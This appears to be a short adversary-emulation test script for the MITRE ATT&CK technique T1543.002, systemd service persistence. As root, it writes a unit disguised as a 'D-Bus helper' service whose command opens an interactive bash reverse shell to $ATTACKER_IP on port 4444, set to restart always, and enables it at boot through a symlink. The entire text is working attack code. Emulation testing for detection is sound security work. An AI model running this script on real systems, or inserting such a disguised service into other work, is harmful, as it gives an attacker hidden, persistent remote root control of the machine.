# id: T1543.002-systemd
# attack: T1543.002
# tactic: persistence
# name: Tạo systemd service độc hại
# executor: victim-root
cat > /etc/systemd/system/dbus-helper.service <<UNIT
[Unit]
Description=D-Bus helper
[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/$ATTACKER_IP/4444 0>&1'
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
mkdir -p /etc/systemd/system/multi-user.target.wants
ln -sf /etc/systemd/system/dbus-helper.service /etc/systemd/system/multi-user.target.wants/dbus-helper.service
